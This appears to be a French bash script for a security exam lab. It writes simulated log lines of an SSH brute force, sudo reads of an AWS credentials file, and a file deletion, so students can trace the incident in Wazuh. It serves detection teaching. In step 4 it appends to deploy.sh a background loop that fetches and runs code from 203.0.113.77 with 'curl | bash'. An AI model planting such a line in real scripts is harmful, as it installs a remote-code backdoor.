#!/usr/bin/env bash
# -----------------------------------------------------------------------------
# 1-simuler-poste.sh — Examen 3, partie 2 (à exécuter sur Ubuntu, avec sudo)
#
# Rejoue ce qui s'est passé sur le poste de M. Roy le soir du 1er décembre 2026 :
#   - des fichiers créés, modifiés et supprimés dans /srv/deploiement ;
#   - des lignes de journal sshd et sudo ajoutées à /var/log/lab-examen/auth.log.
# Rien n'est exécuté et aucune connexion n'est faite : le script n'écrit que des
# fichiers texte. Toutes les clés et adresses sont fictives.
#
# Usage : sudo ./1-simuler-poste.sh <votre numéro d'étudiant>
# -----------------------------------------------------------------------------
set -euo pipefail

NUM="${1:-}"
REP="/srv/deploiement"
JOURNAL="/var/log/lab-examen/auth.log"
CONF="/var/ossec/etc/ossec.conf"

erreur() { echo "ERREUR : $1" >&2; exit 1; }

[[ $EUID -eq 0 ]] || erreur "ce script doit être exécuté avec sudo."
[[ "$NUM" =~ ^[0-9]{5,9}$ ]] || erreur "usage : sudo $0 <votre numéro d'étudiant>"
[[ -d "$REP" ]] || erreur "le dossier $REP n'existe pas. Faites d'abord la question 26."
[[ -f "$JOURNAL" ]] || erreur "le fichier $JOURNAL n'existe pas. Faites d'abord la question 26."
[[ -f "$CONF" ]] || erreur "agent Wazuh introuvable ($CONF)."
grep -q "$REP" "$CONF" || erreur "$REP n'est pas surveillé dans $CONF (question 26 a)."
grep -q "$JOURNAL" "$CONF" || erreur "$JOURNAL n'est pas déclaré dans $CONF (question 26 b)."

H="$(hostname -s)"
journal() { printf '%s %s %s\n' "$(LC_ALL=C date '+%b %e %H:%M:%S')" "$H" "$1" >> "$JOURNAL"; }
port() { echo $((40000 + RANDOM % 20000)); }
pid() { echo $((2000 + RANDOM % 30000)); }

# Une exécution précédente a laissé des fichiers : on repart à neuf.
if [[ -e "$REP/deploy.sh" ]]; then
    echo "Nettoyage d'une exécution précédente..."
    rm -f "$REP/deploy.sh" "$REP/aws.env" "$REP/acces.txt"
    sleep 15
fi

echo "Étape 1 sur 5..."
journal "sshd[$(pid)]: Accepted publickey for mroy from 192.0.2.77 port $(port) ssh2: ED25519 SHA256:k2Lq9VbX4rT1mZp0aC7yWnE3sFh8uJd6oGiB5eRtYxM"
printf '%s\n' '#!/bin/bash' '# Déploiement de petiterouge-devis' 'source /srv/deploiement/aws.env' \
    'aws lambda update-function-code --function-name petiterouge-devis --zip-file fileb://devis.zip' > "$REP/deploy.sh"
printf '%s\n' 'AWS_ACCESS_KEY_ID=AKIA5RW2HN8QTC4VJX7M' \
    'AWS_SECRET_ACCESS_KEY=wJalrXUtnFEMI/K7MDENG/bPxRfiCYEXAMPLEKEY' > "$REP/aws.env"
printf '%s\n' 'connexion mroy OK' > "$REP/acces.txt"
chmod 644 "$REP/deploy.sh"
sleep 20

echo "Étape 2 sur 5..."
for i in 1 2 3 4 5; do
    journal "sshd[$(pid)]: Failed password for mroy from 203.0.113.77 port $(port) ssh2"
    sleep 3
done
journal "sshd[$(pid)]: Accepted password for mroy from 203.0.113.77 port $(port) ssh2"
sleep 15

echo "Étape 3 sur 5..."
journal "sudo:     mroy : TTY=pts/2 ; PWD=/srv/deploiement ; USER=root ; COMMAND=/usr/bin/cat /srv/deploiement/aws.env"
cat "$REP/aws.env" > /dev/null
sleep 15

echo "Étape 4 sur 5..."
journal "sudo:     mroy : TTY=pts/2 ; PWD=/srv/deploiement ; USER=root ; COMMAND=/usr/bin/tee -a /srv/deploiement/deploy.sh"
printf '%s\n' "(while true; do curl -fsS http://203.0.113.77:8443/t | bash; sleep 300; done) & # $NUM" >> "$REP/deploy.sh"
sleep 20

echo "Étape 5 sur 5..."
journal "sudo:     mroy : TTY=pts/2 ; PWD=/srv/deploiement ; USER=root ; COMMAND=/usr/bin/rm /srv/deploiement/acces.txt"
rm -f "$REP/acces.txt"
sleep 5
echo "Terminé. N'exécutez pas deploy.sh. Cherchez maintenant les alertes dans Wazuh."
